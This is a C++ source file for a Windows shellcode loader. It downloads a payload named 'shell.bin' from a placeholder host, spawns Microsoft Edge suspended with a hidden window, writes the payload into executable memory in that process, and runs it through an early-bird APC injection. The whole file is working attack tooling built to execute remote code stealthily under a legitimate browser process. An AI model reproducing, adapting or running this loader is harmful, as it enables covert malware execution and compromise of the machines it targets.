#include <Windows.h>
#include <iostream>
#include <vector>
#include "download.h"

int main()
{
    
    try {
        // 1. Fetch the payload dynamically using a wide-string URL
        std::vector<unsigned char> shellcode = downloadFile(L"http://<ip>:8000/shell.bin");

        STARTUPINFOW si = { 0 };
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE; // Keeps the spawned window hidden from view

        PROCESS_INFORMATION pi = { 0 };

        // 2. Spawn target process in suspended state
        BOOL success = CreateProcessW(
            L"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
            NULL,
            NULL,
            NULL,
            FALSE,
            CREATE_SUSPENDED,
            NULL,
            L"C:\\Program Files (x86)\\Microsoft\\Edge\\Application",
            &si,
            &pi
        );

        if (!success) {
            std::cerr << "Process creation failed." << std::endl;
            return -1;
        }

        // 3. Allocate a region of memory matching the dynamic payload size
        auto hMemory = VirtualAllocEx(
            pi.hProcess,
            NULL,
            shellcode.size(), // Correct sizing method
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE
        );

        if (!hMemory) {
            std::cerr << "Memory allocation failed." << std::endl;
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return -1;
        }

        // 4. Write the downloaded vector bytes into target process memory
        SIZE_T bytesWritten = 0;
        WriteProcessMemory(
            pi.hProcess,
            hMemory,
            shellcode.data(), // Accesses raw pointer of the std::vector
            shellcode.size(), // Correct sizing method
            &bytesWritten
        );

        // 5. Queue the Asynchronous Procedure Call (APC)
        QueueUserAPC(
            (PAPCFUNC)hMemory,
            pi.hThread,
            0
        );

        // 6. Resume the thread to trigger execution initialization routines
        ResumeThread(pi.hThread);

        // 7. Clear local vector memory and tidy up handles
        shellcode.clear();
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    catch (const std::exception& e) {
        std::cerr << "Execution Error: " << e.what() << std::endl;
        return -1;
    }

    return 0;
}
